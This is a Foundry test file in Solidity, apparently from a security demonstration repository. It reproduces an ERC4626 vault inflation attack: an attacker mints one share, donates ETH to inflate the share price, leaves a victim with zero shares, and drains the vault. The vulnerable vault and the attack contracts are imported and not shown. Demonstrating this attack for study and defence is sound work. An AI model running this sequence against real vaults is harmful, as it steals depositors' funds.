// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../vulnerable/ERC4626InflationVulnerable.sol";
import "../attacks/ERC4626InflationAttack.sol";

contract ERC4626InflationTest is Test {
    ERC4626InflationVulnerable public vault;
    ERC4626InflationAttack public attacker;

    address hacker = address(0x1);
    address victim = address(0x2);

    function setUp() public {
        vault = new ERC4626InflationVulnerable();
        attacker = new ERC4626InflationAttack(payable(address(vault)));

        vm.deal(hacker, 20 ether);
        vm.deal(victim, 10 ether);
    }

    function testERC4626InflationAttack() public {
        // 1. Hacker deposits 1 wei to mint 1 share
        vm.startPrank(hacker);
        attacker.seedFirstShare{value: 1}();
        assertEq(vault.balanceOf(address(attacker)), 1);

        // 2. Hacker donates 10 ETH directly to inflate share price
        attacker.donateToInflate{value: 10 ether}();
        vm.stopPrank();

        // 3. Victim deposits 5 ETH -> shares round down to 0
        vm.prank(victim);
        uint256 victimShares = vault.deposit{value: 5 ether}();
        assertEq(victimShares, 0, "Victim should receive 0 shares due to inflation rounding");

        // 4. Hacker withdraws 1 share and drains the victim's 5 ETH
        vm.prank(hacker);
        attacker.drainVault();

        assertEq(address(vault).balance, 0, "Vault should be completely drained");
        assertGt(hacker.balance, 14.9 ether, "Hacker profited victim's 5 ETH");
    }
}
